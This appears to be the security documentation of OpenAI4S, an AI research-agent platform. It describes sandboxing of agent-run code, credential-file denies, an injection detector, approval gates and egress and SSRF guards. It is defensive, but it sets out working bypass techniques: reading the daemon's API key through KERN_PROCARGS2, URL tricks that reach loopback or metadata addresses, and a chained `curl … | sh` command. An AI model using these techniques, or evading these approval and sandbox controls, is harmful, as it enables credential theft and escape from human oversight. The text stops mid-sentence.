# Security

> ⚠️ Read this before exposing the daemon beyond `localhost`.

Python/R scientific workers now have an OS-sandbox adapter at their spawn
boundary. On macOS it uses Seatbelt (`sandbox-exec`); on Linux it uses
bubblewrap. The default `OPENAI4S_KERNEL_SANDBOX=auto` performs a real startup
self-test, enforces the boundary when available, and otherwise continues with a
high-visibility **degraded** status. Use `enforce` to fail closed before a worker
starts, or `off` for an explicit trusted-host opt-out. Unsupported/degraded is
not equivalent to sandboxed; keep the default loopback bind even when the
self-test passes. Team-mode local Cells are stricter: their session read policy
is an authorization boundary, so `auto` may not degrade, `off` is refused, and
a missing backend or incomplete/failed self-test prevents the Cell from
starting.

The sandbox makes the host filesystem read-only to a worker except for the
session workspace and its private temporary directory. Raw worker network is
blocked unless the trusted host-global
`OPENAI4S_KERNEL_ALLOW_RAW_NETWORK=1` escape hatch is set. Host-side Web/MCP
services remain available through audited Host RPC. In a single-user
deployment with egress mode `ask` or `allowlist`, a Cell can also reach
allowlisted hosts over HTTP(S) through the Host egress proxy -- on macOS
through the one loopback port the sandbox re-opens, on Linux through a unix
socket into a network namespace that stays private; see
[Kernel network through the egress proxy](#kernel-network-through-the-egress-proxy-g-76).
Team-mode and WSL Cells have no network. This boundary covers
Python/R kernels and their subprocesses; the separate local `compute/jobs`
surface remains a privileged local operation and must not be treated as an
untrusted multi-tenant sandbox.

One file outside those two is writable on macOS: LLVM OpenMP's registration
file, `/private/tmp/__KMP_REGISTERED_LIB_<pid>`, matched by an anchored
pattern, never `/tmp` itself. libomp hardcodes that path (macOS has no
`/dev/shm`, and the runtime ignores `TMPDIR`), and without it every Cell or
`Rscript` that loads libomp printed `OMP: Warning #179`. A team-mode kernel
does not get the allowance. On Linux bubblewrap's private `/dev/shm` already
takes the registration, so no rule is needed there.

For a team-mode local Cell (including a first-action `exec_background` worker),
the verified policy additionally hides the entire OpenAI4S data directory,
other members' `users/<name>` areas in writable `OPENAI4S_DATA_ROOTS`, and the
canonical system temporary directory where stale sibling kernel directories
may remain. It re-exposes only the current workspace and private kernel temp as
writable, plus exact read-only roots needed by this session: its runtime and
authorized Skill sidecars, its owner's personal data area, and its opaque
checksum-verified Artifact input cache. A bounded no-follow inventory refuses
a pre-existing workspace hardlink whose other name is outside the workspace.
Data roots that overlap the system temporary directory are rejected in team
mode instead of silently hiding their shared/read-only content or reopening
another user's namespace.

This is a boundary around OpenAI4S-managed tenant data, **not** general hostile
same-UID containment. The kernel retains read access to ordinary host paths
outside those managed roots (for example unrelated files in the daemon
account's home), and an arbitrary non-OpenAI4S process running as the daemon's
Unix UID remains inside the operator trust boundary. Use separate OS accounts,
containers/VMs, or equivalent resource-plane isolation when users must be
mutually hostile at the host-filesystem level.

The targeted credential-file denies cover the configured `OPENAI4S_DATA_DIR`
**and** the well-known default `~/.openai4s` instance (resolved and
de-duplicated). Building the deny set from a single data directory left the
default instance's `access-token`, worker-bootstrap secret, `shares/` and
`openai4s.db` readable to an enforced cell whenever `OPENAI4S_DATA_DIR` was
redirected — a CLI run with a custom data dir, a benchmark, the test suite, or a
second daemon. Both instances' credential files are denied regardless of which
one the running daemon uses; non-default secondary instances (a third data dir
with no relation to either) remain outside this set and rely on the same-UID
trust boundary above. On macOS the denies also cover the directories in which a
daemon exchanges files with the helper of a compute provider, wherever they are
(they go by the name), because a `docker login` saves its password in one (the
docker CLI row under
[BYOC provider import-time secret scrubbing](#byoc-provider-import-time-secret-scrubbing)).
A Cell cannot make a directory of that name either, so no `byoc:*` provider runs
from inside a Cell there.

On Linux a bubblewrap Cell sees each of these two data directories through an
empty mount, if the directory exists when the sandbox of its kernel is set up.
Only the entries that hold no credential are bound back over it: read-only, or
writable where the directory lies in the workspace. A credential is therefore
not there for the Cell whenever it is written, and neither are the database's
journal, `-wal`, `-shm` and upgrade copies. In return, any other entry that
first appears at the top of a data directory shows only in a kernel started
later, and the Cell cannot add one there itself. Setting up the sandbox also
creates any missing `shares` and `cluster-workspaces` folder in such a directory
(empty, owner only). From a team Cell the whole configured data directory is
hidden, as described above.

Two cases are weaker:

- A data directory that does not exist when a kernel's sandbox is set up, such
  as `~/.openai4s` while `OPENAI4S_DATA_DIR` points elsewhere, is neither created
  nor hidden. That kernel's Cells can read what a daemon started later on that
  directory writes there.
- Where the data directory is itself the workspace, its credential files are
  masked one by one, and so are the database files where `openai4s.db` is a
  symbolic link to a file elsewhere. Such a mask covers only a file that exists
  when the kernel starts, which is why the Store keeps an empty
  `openai4s.db-journal` beside the database. A kernel can still start with one
  of these files unmasked:

  - the journal, when the kernel starts after a write in SQLite's DELETE mode
    deleted it and before a Store of this build next opened or wrote the
    database. Such a write comes from an external tool, a build of this schema
    that does not keep the journal, or OpenAI4S 0.1.0 or 0.2.0, which do not
    refuse a newer schema;
  - another instance's journal, created after the kernel started;
  - the journal, when the kernel starts before any Store of this build has
    opened that data directory, as the Jupyter bridge, which opens no Store, can
    do right after an upgrade (read in the code, not run);
  - `-wal` and `-shm` of a database another tool switched to WAL, which the
    Store leaves in WAL with no journal, when the kernel starts after the last
    connection to it closed and deleted them.

**macOS — reading the daemon's exec-time environment.** On macOS a process's
argument and environment block is reachable through `sysctl(CTL_KERN,
KERN_PROCARGS2, <pid>)`, and for a daemon whose LLM key is configured by
environment variable / `.env` that block holds the key in cleartext. Linux
exposes the same block through procfs, and what refuses the read there is a
different mechanism, described after the macOS discussion below.
The Seatbelt profile denies the `process-info` introspection class (for other
processes) **and** the `kern.proc` sysctls. Between processes in different
sessions the kernel gates the KERN_PROCARGS2 read behind both authorization
paths, and passing *either* allows it, so **both** denies are required and
neither alone suffices.

That gate applies only when the reader and its target are in **different
sessions**; a reader in its target's own session is let through with both
denies in place (measured on macOS 26.6). The daemon is not reliably detached:
`start.sh` runs `openai4s serve` in the foreground, and only `serve --detached`
calls `setsid`. The guarantee comes from the reader's side instead:
`PipeTransport` starts every kernel worker with `start_new_session=True`, and
the BYOC provider helper is spawned the same way, so neither a cell nor a
provider shim is ever in the daemon's session, however the daemon was launched.
That flag therefore carries security weight on macOS.
`test_an_enforced_kernel_cannot_read_its_daemons_environ` drives the real
kernel spawn path and fails if the flag is dropped.

Verified end to end against a live daemon under `enforce`: with the denies
removed a cell recovers the daemon's real API key via KERN_PROCARGS2
(fingerprint match); with them in place the cell's `sysctl` returns `EPERM` and
the key is not recovered, while a normal analysis turn and the science stack
(numpy/pandas, matplotlib, scikit-learn `n_jobs=2`, multiprocessing,
subprocess, an R cell, urllib HTTPS) keep working.

What the denies cost: an enforced cell can no longer query other processes'
details. `psutil.process_iter()` and `psutil.Process().children()` raise
`PermissionError` (measured on macOS 26.6 with psutil installed). loky's
`kill_process_tree` calls `Process().children()` when psutil is present, yet
`executor.shutdown(kill_workers=True)` still completed in the same measurement,
and joblib `Parallel` is unaffected. The denies cannot be
narrowed without reopening the read, because KERN_PROCARGS2 is named under
`kern.proc`. A process's reads of its *own* details are unaffected.

What the denies do **not** cover is a process in the cell's *own* session, for
example a same-UID sibling the cell started. That read stays open, which is
consistent with the same-UID trust boundary above. As defence in depth,
macOS deployments running untrusted cells can also keep the key in the keychain
SecretBroker (the `auto` default), where it is never placed in the daemon
environment at all.

**Linux — reading another process's environment.** Linux exposes the same
block as `/proc/<pid>/environ`, and again as `/proc/<pid>/task/<tid>/environ`.
The single-user bubblewrap policy keeps the host PID namespace, so that an
interrupt can be delivered to the worker bubblewrap starts, and that leaves the
daemon's procfs entries visible to a cell. What refuses the read on a default
install is bubblewrap's user namespace, not a mount. For a daemon running as an
ordinary user with a bubblewrap that is not installed setuid, bubblewrap always
puts the cell in a new user namespace. Every `environ` open goes through the
kernel's ptrace read check (`cap_ptrace_access_check`), which allows it only to
a caller in the target's own user namespace holding at least the target's
capabilities, or to one with `CAP_SYS_PTRACE` in the target's namespace. A cell
in bubblewrap's child namespace is neither, so the read fails for every process
outside the sandbox and by every path: the daemon's `environ` and
`task/<tid>/environ`, MCP stdio connector children (a connector's declared
`env`, credentials included, is their exec-time environment), and a `uv run`
parent. A daemon running as root fails the same check another way, because
bubblewrap drops the cell's capabilities. The policy's
`--ro-bind /dev/null /proc/<daemon>/environ` mask is a single-file backstop
behind the check; it covers neither
`task/<tid>/environ` nor any other process. Setuid bubblewrap (older EL7-style
installs) runs the cell without a user namespace, as the daemon's UID in the
daemon's namespace, and there those other paths stay readable: use an
unprivileged bubblewrap, or keep keys out of the daemon's environment through
the SecretBroker. Team read isolation and WSL policies add `--unshare-pid`, so
their `/proc` shows only the sandbox's own processes. This account of the Linux
boundary follows the kernel's check and has not been measured: the Linux tests
in `tests/test_sandbox_credential_denies.py` inspect bubblewrap's argv, and
`harness.smoke.linux_sandbox` does not read another process's environment from
inside the sandbox.

[`openai4s.security`](../openai4s/security) adds independent policy layers:

| layer | env (default) | what it does |
|---|---|---|
| **OS kernel sandbox** | `OPENAI4S_KERNEL_SANDBOX` (`auto`) | Seatbelt/bubblewrap detection + write/network self-test; `enforce` fails closed, `auto` reports degradation |
| **Child environment allowlist** | always on | rebuilds the Python/R environment from explicit runtime names; daemon LLM/API/cloud/OAuth secrets and loader-injection variables are not inherited. The BYOC provider helper is exec'd from its own exact list (see [BYOC provider import-time secret scrubbing](#byoc-provider-import-time-secret-scrubbing)) |
| **Pre-exec classifier** | `OPENAI4S_SAFETY` (`heuristic`) | screens every *agent-authored* Python/R cell (`heuristic` / `llm` / `off`); an opted-in user's REPL Cell skips this classifier but still enters the worker sandbox and audit path |
| **`dlopen` audit hook** | `OPENAI4S_SAFETY_AUDIT_HOOK` (on) | `sys.addaudithook` refuses `ctypes.dlopen` of a `.so` from an agent-writable path |
| **Biosecurity screener** | `OPENAI4S_BIOSECURITY` (on) | trajectory screener (ALLOW / ESCALATE / BLOCK) on biosecurity-relevant content |
| **Injection detector** | `OPENAI4S_INJECTION_SCAN` (on) | annotates tool-returned content (web / PDF / MCP) so the model treats it as **data, not instructions** |
| **Egress allowlist** | `OPENAI4S_EGRESS`, else the Settings → Network switch (`egress_mode` setting, read per request; default `ask`) | `ask` (G-87): the agent's `web_fetch` / `web_download` to a host outside the categories switched on in Settings → Network raises the domain approval card, and an unattended run is refused naming the host and the setting; every redirect hop the Host follows is decided the same way, so a listed host's 302 to an unlisted one raises a card naming that host before it is reached, and is not followed unless approved (R1-NET-3; `verify_dois` / `web_fetch_many` by DOI never ask and refuse such a hop; `verify_dois` reaches only `api.crossref.org`, `api.datacite.org` (R1-LIT-21) and `doi.org`, all in the Literature & preprints category); loopback never asks, nothing is hard-blocked for the Host tools, and Cell admission is unchanged. A Cell's own HTTP(S) through the egress proxy is held to the same lists (G-76): in `ask` a request to another host waits on the same domain card, one per host per session, and an unattended run is refused at once (H-62); in `allowlist` it gets a 403 naming `request_network_access` instead of a card. `allowlist`: application policy for `web_fetch` / `web_search` and authorized `host.bash`; the OS sandbox is the separate raw-network boundary. Under allowlist a new Cell is admitted only when that sandbox has proven it blocks raw network (`enforced`, self-test passed, and `network_policy` `blocked`); otherwise the Cell is refused before it runs, with `egress_boundary_unavailable`. A remote kernel is always refused |
| **Fake-IP DNS bridge** | `OPENAI4S_ALLOW_FAKE_IP_DNS` (`off`) | accepts RFC 2544 `198.18.0.0/15` proxy answers only for a hostname in the built-in/user-approved egress catalog; IP literals and every other private/metadata range remain blocked |
| **Remote-compute confinement** | `OPENAI4S_COMPUTE_CONFINEMENT` (`auto`) | the provider helper runs inside a real OS boundary — Seatbelt on macOS, bubblewrap on Linux — that puts the user's home out of reach — a `tmpfs` over it on Linux; on macOS a denial of `file-read-data` *and* `file-read-xattr`, since an xattr on macOS routinely holds the file's own bytes and `getxattr` was serving what `open` refused — confines writes to the job's stage directory, and (macOS) denies the keychain services, because the credential is read *by securityd* and no file rule covers that. Docker would be another way around the file rules, since it mounts the home folder for whoever talks to it: on Linux its default socket is hidden, and on macOS a helper can connect to no unix socket but its own and the system's for looking up addresses, unless it is the nvidia provider's. `available()` proves it by establishing a boundary and probing it from inside, with the interpreter the helper runs under, not by `which`; the helper re-checks from inside before reading a credential and exits 71 without acting if it does not hold. **The network is deliberately not isolated** (`network_isolated: false`) — calling a provider's REST API is the helper's whole job, so outbound egress is a separate capability and is not enabled. `enforce` refuses `byoc:*` ops only where no boundary can be established: no `bwrap`/`sandbox-exec` on `PATH`, a host that fails the self-test (e.g. unprivileged user namespaces disabled, or an interpreter under `$HOME` that cannot start inside the boundary), or a platform with no backend — and it refuses on *every* op, not just submit. `auto` degrades visibly in those same cases; `off` skips the wrapping entirely (see [`docs/compute.md`](compute.md)) |
| **Secret store** | `OPENAI4S_SECRET_STORE` (`auto`) | credentials behind an opaque reference in the system keychain (after a real round-trip self-test) or the process environment; `auto` **fails closed** when neither is available. Plaintext is reachable only by asking for it by name, and no obfuscated-file fallback exists |
| **Data-dir permissions** | always on | the data dir is `0700` and the database (plus any `-wal`/`-shm`) is `0600`; POSIX only — Windows needs an ACL, and the posture reports `supported: false` there rather than claiming a boundary |
| **Browser response headers** | always on | the app shell permits only external same-origin scripts; the exact vendored Ketcher editor document additionally needs `unsafe-eval` for its upstream runtime. App-origin Artifact bytes remain script-free. Executable HTML previews require a scoped grant on the other loopback origin, with a response-level sandbox and closed fetch directives. `nosniff`, framing policy, and `Referrer-Policy` apply at the response boundary. `Permissions-Policy` denies camera, geolocation and microphone everywhere except one directive: the workbench document itself (the shell at `/` and its deep links) gets `microphone=(self)` so composer voice input can ask for the microphone; satellite pages, previews, the sandbox origin and the API keep `microphone=()`; see the preview limitations below |

An optional contact email (Settings → Network) is added on the wire only to
requests whose HTTPS host and path are NCBI E-utilities (`email`, `tool`),
Crossref or OpenAlex (`mailto`) and Europe PMC REST (`email`), matched exactly
(`network_prefs.CONTACT_RECIPIENTS`): a look-alike or child host, another path,
plain HTTP or another port gets nothing. It is removed from the final URL and
from a failure's message before either reaches the transcript.
With none saved, the first request in a session that would carry it asks the
user once on the question card (H-60): an address typed there is saved as that
setting, and a skip is remembered for the session. Only text that is exactly
one address is saved; nothing is inferred. No UI attached, an Auto Mode run and
team mode (where only an administrator changes the Network page) skip without
asking, and the answer never passes through the model.

`web_fetch` rejects loopback and private-network targets by default to reduce
SSRF risk. An address is such a target when `ipaddress` calls it private,
loopback, link-local, reserved, multicast or unspecified, or when the kernel's
egress proxy would refuse it: as not globally routable (R8-REV-5), or as
site-local (`fec0::/10`, which `ipaddress` counts as global; R10-REV-3). So
the Host's tools are never laxer than the proxy. None of the six flags is set for
100.64.0.0/10, the shared address space where a carrier-grade NAT, one
cloud's metadata service (100.100.100.200) and the peers of a mesh VPN live;
every release from 0.1.0 to 1.0.2 asked the flags alone and fetched from it.
`openai4s share import` makes the same two checks. The check resolves each hop's host once
and the request dials the
addresses it checked (R1-NET-4), so a resolver whose second answer is
loopback gets no second lookup; HTTPS still verifies the certificate against
the host name, and a name that did not resolve at check time is checked
again when it is dialled. Through a proxy none of that holds: the check is
made on what this machine's resolver answers and the proxy looks the name
up for itself, so a name the two answer differently, or one only the proxy
resolves, goes where the proxy takes it. A proxy from the system's network
settings (macOS, Windows) counts as one, and refusing private addresses is
then the proxy's to do. A proxy written `https://` is not spoken to over
TLS by a checked request to an `https://` URL: the request starts with a
`CONNECT` in the clear, which carries the user name and password from the
proxy's URL where it holds both (the upgrade notes say when that is new).
The endpoint probe and an HTTP MCP connector open their URL with a client of
their own, and each dials the addresses the check hands back as well
(R9-REV-1). From 0.2.0 to 1.0.2 each looked the name up a second time, so a
name that answered a public address, or nothing, to the check and
169.254.169.254 afterwards was probed, and the connector's first POST went
there with the headers configured for it; `web_fetch` returned such a page's
body in every release from 0.1.0 to 1.0.2. The search tools that share the
check call a fixed vendor address and resolve it themselves. The
host that is checked is the one the client dials (R7-LEAD-3): the check asks
urllib's own client, which decodes the authority before it looks for the
port and takes a `user@` for part of the name. Read any other way,
`http://127.0.0.1%3A8760/` was checked as a name no resolver knows and
dialled as 127.0.0.1. With no proxy in between, a checked connection dials
the checked host and no other. A
guarded hop therefore always takes the standard-library transport, and the
optional `requests` one only carries a request the guard does not check, and
of those only a URL whose authority every client reads one way: a name or a
bracketed address in ASCII with a port in digits (R7-LEAD-5). `requests`
ends an authority at a backslash, keeps most escapes in a host name and
encodes an international name by IDNA 2008. In 0.2.0 to 1.0.2, where it
was installed, it carried every hop of a `GET` through this client (a
`web_fetch`, a `web_download`, the daemon's other such requests), while
`web_probe`, a `HEAD` `web_fetch` and a keyed `web_search` `POST` went
through the standard library; `http://127.0.0.1:8760\@public.example/`
passed this check as `public.example` and was fetched from 127.0.0.1.
A host that is not ASCII is written in ASCII before any of this (R9-IDN-1),
as the name the rules read: in lower case, then spelled by the standard
library's codec. urllib sends a host the way the URL writes it, so such a
name failed where the `Host` header is put together, or went out in raw
Latin-1 bytes; `requests` had spelled it itself, and stopped carrying a
checked hop with R1-NET-4. So the resolver, `Host`, TLS and the approval
card are given one name. Only a host and a port in digits are rewritten,
and only where the name comes out as a plain one and is what a resolver is
asked for the host in lower case. A host in the percent-escapes of its
UTF-8 bytes is read as that text first, and a redirect's `Location` is
written the same way (R9-IDN-2), so a later hop is checked, resolved and
greeted under one name as the first is. A hop that is still not in ASCII
after that is not requested (R9-IDN-3): it is refused before the rules are
asked or anything is resolved, and the refusal says to write the host in
ASCII. A `web_fetch` or `web_download` call whose URL is refused for the way
it is written, so or by the guard (a user name, two readings, a host in
numbers, a port that is none), is refused by the Host before it raises an
approval card for the call (R9-CARD-2): the domain card of `ask` mode named
the host the rules read in a URL that was never requested. Each hop of a
redirect is refused for its writing the same way, before the rules are
asked about it (R9-CARD-3): no card is raised for a `Location` written so,
and under `allowlist` the answer is that refusal and not the list's. A host
with a `*` in it, as the client reads it (`http://*.example/x`,
`https://*/x`, `%2A`), is refused the same way (item 22): no one host is
requested for it, and the domain card and a download's own card named
`*.example` or `*`, which "always allow" saved as a rule for every host it
matches. What
is judged for a host that is not ASCII is what the client would put in
`Host`: the host, a user name before it and the port after it, with the
escapes decoded.
Handed on as they were written, most of these were refused further down or
failed
where `Host` is put together, after the rules and the resolver had been
asked about them, and the rest were sent with `Host` in raw bytes: a name
within Latin-1 with an escape, a no-break space or a character like `!`
beside it (`bücher%65.example`, which the client reads as
`büchere.example`), and a name in ASCII with a no-break space beside its
port, which `int` reads past. Of 2,956 authorities, every character of
Latin-1 typed and in escapes in five places, 134 were sent that way and 282
ended in a `UnicodeEncodeError`; 1.0.2 sent 770 of them that way without
`requests`, and none with it. Now 1,457 are refused first and none is sent
under a `Host` that is not ASCII. The host is rewritten,
and refused, where `web_fetch`, `web_download` and `web_probe` open a URL
and where the web tools make their other requests by GET. An endpoint's
readiness probe and an HTTP MCP connector check a URL with the same guard,
`share import` checks one with its own, and each hands the URL to its client
as it was configured: none of them rewrites the host.
Nor is a port read where it is not written as one (R9-PORT-1). `http.client`
reads a port with `int`, which takes white space around the digits, a sign
before them and an underscore between them, and the client named the server
by the text that was typed: `plain.example:%208080` was dialled on 8080 under
`Host: plain.example: 8080`, `:+8080` and `:8_080` as they stand, and
`:%0D%0A%098080` under a `Host` header folded over two lines. A line feed or
a carriage return alone raised `http.client`'s bare `ValueError`. A port
above 65535 was the resolver's to read: glibc takes it modulo 65536, so a
URL that named a port 65536 above the one a server listens on reached that
server and named it by the number written, while the macOS resolver answers
nothing for such a port. The guard now reads a host only where what follows
it is nothing, or a colon and a port in ASCII digits no greater than 65535.
Any other URL names no host and port a request can be sent to, as one with
a port that is no number already did, and nothing is resolved or dialled
for it; an endpoint's readiness probe, which asks the same guard, reports
it as not ready. 1.0.2 sent these the same way from `web_probe`, and from
`web_fetch` where `requests` is not installed; where it is, `requests`
refused them itself.
The network rules read that same host (R7-REV-1): a URL host's
percent-escapes are decoded before the allowlist, a deny rule or the approval
card sees it, so `http://gr%61nted.example/` is checked as `granted.example`,
the host it is fetched from, and a URL pasted as a rule is stored the same
way. A URL the rules and the client still read differently is not requested
at all, and nothing is resolved for it: one with a user name before the host,
one whose escapes decode to a `/`, an `@` or a space in the host, one the
client has no host for, one the rules read no host in. Nor is one whose host
is written as numbers and is not an address in dotted form (R7-LEAD-6):
a resolver dials `16843009`, `0x01010101` and `1.1.257` as 1.1.1.1, and
`2130706433` and `127.1` as loopback, while the rules read the text, so a
rule denying `1.1.1.1` said nothing about `http://16843009/` (0.2.0 to 1.0.2
read and dial it the same way). Which numbers a resolver takes differs by
platform, so none is read as its address: write `a.b.c.d`. The kernel's
egress proxy takes no such host either. That refusal comes
before the override below.
`OPENAI4S_ALLOW_PRIVATE_FETCH=1` is an explicit trusted-local
override (useful for testing a service on `127.0.0.1`); it does not weaken the
kernel OS sandbox or authorize arbitrary worker networking.

Every hop of a Host-side web request is an `http://` or `https://` URL,
written as one (R7-LEAD-2). A redirect to anything else -- `file:`, `data:`,
`ftp:`, or a URL in the `URL:` wrapper that only urllib strips -- is refused
before anything is asked, resolved or opened, and the opener these requests go
through has no handler for a file, an FTP server or a `data:` URL. Redirects
are followed by hand so that every hop is checked, and a hop used to be opened
like a first URL: `Location: file:///...` returned a file of the daemon's
machine as the page wherever the standard library carried the hop, under
every egress mode (`requests` has no adapter for another scheme).

A managed endpoint's readiness probe is checked the same way before it is
sent, and it stays on the origin it was sent to (R7-LEAD-4): a redirect is
followed only to the same scheme, host and port, as urllib reads them and
as they are written (`host:443` and `host` are two), and the probe is sent
to an `http(s)` URL or not at all. `urlopen` followed a
redirect wherever it pointed, so an endpoint that answered its live route
with `Location: http://127.0.0.1:<port>/` turned the probe's yes-or-no into
whether that loopback port answers. The daemon's own endpoint, whose URL is
exempt from the check, could send the probe the same way.

A host longer than a name can be, 253 characters, is refused (R10-REV-1).
The IDNA and Punycode codecs that spell a host take time that grows with the
square of a label's length, and a call reads its host several times over:
for its rule, for each text a deny is asked about, for the card and for the
request. A cell's own URL, or any server's `Location`, could hold a call for
many seconds that way, and each host a deny for a fetch was asked about
stayed in a cache at whatever length it came. Such a host is refused before
a rule or a resolver is asked, a rule for a fetch reads it as it is written,
and no codec is handed it. A label under `xn--` longer than 63 is not
decoded, and a host of 253 characters or fewer that holds one is still
requested.

Nor does a request header carry a line break (R10-REV-5). `user_agent` is
the caller's text, and `http.client` refuses a bare line break in a header
while it lets one through that a space or a tab follows: the folded form of
a header, which goes out as a second line. A header with either character
in its name or value is refused before anything is sent.

A response that ends before the `Content-Length` it declared is an error,
not a body (R10-REV-2). `http.client` hands back what arrived, and a
download cut in half would otherwise take the place of the file that was
there.

Settings -> Compute's connection test follows no redirect at all (R7-LEAD-7).
It carries a provider's saved key in `Authorization`, and `urlopen` re-sent a
redirected request, with that header on it, to whichever host the answer
named: a host `egress.check_url` was never asked about, and not the one the
key was saved for. A redirect is now reported as the HTTP status it is, and
the test's HTTPS client verifies against the system roots like the others.

The Windows launcher separately detects Clash-style Fake-IP DNS inside WSL and
sets the narrower `OPENAI4S_ALLOW_FAKE_IP_DNS=1` process flag. This is not a
private-network override: only a hostname already present in the egress catalog
(or explicitly granted by the user) may use a synthetic `198.18.0.0/15`
answer. A literal address, an unlisted hostname, a credential-endpoint child
hostname, loopback, link-local, metadata, and every other private range still
fail closed.

Additional enforcement: an opencode-style **permission broker** gates
risk-bearing tools, a **secret-file guard** blocks `.env` / `*.key` / `id_rsa`
from file tools. Within the explicitly trusted workspace root, the guard also
blocks every relative path that descends through `.ssh` / `.aws` / `.gnupg` /
`.docker` / `.kube` / `.azure` / `.config/gcloud` / `.config/gh`, whatever the
file is called. The root itself is the trust boundary: deliberately choosing a
workspace already inside one of those directories does not reapply its parent
segments and make the whole workspace unusable. The guard checks the path
obtained by resolving the caller's string, so an already-present symlink alias
cannot hide a secret path beneath that root. On POSIX, actual file operations
then pin the workspace and each parent with descriptor-relative (`dir_fd`,
openat-style) traversal, use `O_NOFOLLOW` for each acquired entry, and validate
and consume reads through the same file descriptor; writes and downloads
publish through that pinned parent. Regular files opened for consumption with
multiple hard links are refused rather than guessed safe. Native Windows lacks
these required capabilities, so the affected operations fail closed instead of
falling back to a pathname `os.replace` or check-then-open sequence. This closes
concurrent userspace namespace-substitution windows; it is not a claim to
withstand a compromised host kernel or arbitrary changes to kernel filesystem
semantics.
The alias check completes a bounded, no-follow inventory of the workspace
before using a candidate; an unreadable, timed-out, or entry-truncated
inventory is refused rather than treated as proof that no credential alias
exists.
When Stage 7 `auto_review` is enabled, the wider credential name tier is
evaluated before even a permissive default file rule. A match is
promoted to an audited `ask`: an attached channel shows it to a human, while a
headless run is refused by deterministic credential policy before Guardian can
authorize it. Recursive content search follows the same split because its
eventual file set is discovered only after approval. File-tool paths are
workspace-confined. `host.bash` binds
its canonical working directory to the workspace or an explicitly trusted
extra root, but it does not parse every command argument as a path jail:
outside reads can remain possible, and outside writes are not an OS guarantee
when the sandbox is off or degraded. Approval requests are durable SQLite
records. They survive broker/daemon recreation and are resolvable by ID; the
absence of a browser subscriber never silently allows a request. Outside an
explicitly enabled Stage 7 `auto_review`, headless execution defaults to deny
unless the operator explicitly sets `OPENAI4S_UNATTENDED_APPROVAL=allow`.

A refusal that no approval can change is answered before the approval gate,
so nobody is asked to approve a request that would then fail: for `host.bash`,
the static safety precheck, secret paths, the egress allowlist and a loaded
Skill's `host_only` network manifest; for `web_fetch`, `web_download` and
`request_network_access`, a destination the bound manifest does not declare.
The refusal names the Skill and the domains it allows, and the Cell receives
that reason, not a generic "host authorization unavailable". `authorize_bash`
still runs the same checks at issuance, where they are the boundary.

A `host_only` manifest limits only the requests that Skill's own helper code
(its `kernel.py` sidecar) makes. The worker-side SDK names the Skill whose
sidecar is on the calling stack (`attribute_caller` in `openai4s/sdk/host.py`),
the dispatcher strips that marker before anything else reads the arguments,
and `skill_network_admission.frame_scope(frame, caller_skill=...)` holds the
request to that Skill's declared domains. Native tools (`web_fetch`,
`web_search`, `science_search`), the agent's own Cell code calling `host.*`,
and its `host.bash` keep the session's ordinary network policy. Attribution
only ever narrows: a forged marker limits its caller, a missing one leaves the
call under the session's policy. Loading a `host_only` Skill still requires a
kernel whose measured sandbox cannot reach the network except through the
Host, so the helpers cannot bypass their limit with raw sockets.

The model is told the kernel's limits before it meets them. The Web and CLI
system prompts carry a "Kernel environment" paragraph built from the sandbox
configuration (`openai4s/kernel/constraints.py`; no worker, no self-test):
whether direct network from Cells and `host.bash` is blocked, and where the
egress proxy applies, which hosts they reach through it and that any other
host means `request_network_access` (G-76), that installs
into an existing environment are refused and `env_setup` / `host.env.create`
is the route instead, that writes are confined to the workspace, and which
Python and R the kernels run on (home written as `~`). A Cell whose package
install the sandbox refused gets a one-line hint in its Observation saying so.
This is guidance, not enforcement: what a Cell can actually read or reach is
still decided only by the OS sandbox.

That install route asks every time (`env_setup` defaults to `ask`), and the
card names the packages and the environment they go into, says when that is the
environment OpenAI4S itself runs in and when other sessions using it see the
packages (when the request carries `target_is_app_env` / `affects_all_sessions`),
and says how to undo the install. An install is never
remembered: its card offers only "once", an allow sent with a wider scope is
recorded as once, the rules API refuses to save an allow rule for `env_setup`
or for a `bash` pattern that installs packages (`pip install …`, `conda
install …`, `install.packages(…)`), and the resolver ignores any such allow
row that already exists (`installs_packages` in `openai4s/storage/permissions.py`).
A deny rule still applies. It installs into
the interpreter the session kernel runs, not the daemon's own, and pins every
package that interpreter already has, so an install can add packages but never
move an existing one: a resolver conflict is reported as a refused version
change. A requested name that pip would read as an option (one starting with
`-`, such as `--index-url=…` or `-r file`) or that carries a control character
is refused before anything runs. The agent's installs (`env_setup` /
`host.env.create`) accept only package names from the index, optionally with
`[extras]` and version clauses (`numpy==2.0.1`, `scikit-learn>=1.4,<2`): a path,
a `file:`, VCS or HTTP URL, a PEP 508 direct reference (`pkg @ url`) or an
environment marker is refused, because it is an install source whose build code
would run as the daemon user outside the kernel sandbox. The install runs that environment's
interpreter (its `.pth` files and sitecustomize first) and the build backends
of what it fetches, so it gets the kernel's scrubbed child environment plus
pip/uv settings (`PIP_*`, `UV_*`) and proxy variables — not the daemon's
provider keys — and a fresh working directory. The proxy, conda channel alias
and PyPI index saved on Settings → Network are added as `HTTP(S)_PROXY`,
`CONDA_CHANNEL_ALIAS` and `PIP_INDEX_URL` / `UV_INDEX_URL` where the server's
environment does not already set them; a URL with a user name or password is
refused there, because settings are stored in plain text. It is not run inside the OS
kernel sandbox, because pip needs the network and write access to the
environment's site-packages; it can still read what the daemon's user can
read, which is why every install asks first.

A durable card is not a replay token. While the daemon is still running, a
decision wakes the exact blocked call. After a daemon restart that thread is
gone: approving the surviving card records that the old operation **did not
execute**, appends an argument-free `permission_resolution` marker to the
Action Ledger, and returns `requires_continue=true`. The browser then requires
an explicit **Continue and replan** action. Conversation/project/global choices
persist the selected standing rule. A `once` choice instead creates one exact
`root_frame_id` + tool + permission-target grant, expires after 15 minutes, and
is consumed atomically only when a fresh matching action reaches an `ask`
decision. Stored/redacted approval payloads are never executed as arguments.

The approval card defaults to `once`, so no standing rule is written unless
the user picks a wider scope. For `host.bash` the card then offers the exact
command, a prefix of it (`python3 -c *`, `which *`) and `*` (never the default).
A prefix is offered only for a single simple command (quote-aware: the `;` in
`python3 -c "a; b"` is quoted), only from plain words, and never for a program
whose arguments are themselves a command (`bash -c`, `env`, `sudo`, `xargs`, …).
A two-word command (`Rscript analysis.R`) is proposed at its program
(`Rscript *`). A prefix rule `<command> *` whose stem has no wildcard of its own
also matches the bare `<command>`, so a rule saved as `Rscript analysis.R *`
answers `Rscript analysis.R` itself and nothing else new (not
`Rscript analysis.Rx`, not another program).
Because `*` in a rule spans shell metacharacters, a wildcard `bash` allow rule
authorizes only a target that is one simple command: `git *` allows
`git push` but not `git x && curl … | sh`, which asks again unless a rule spells
it out exactly. The explicit allow-everything `*`, every `deny` rule and every
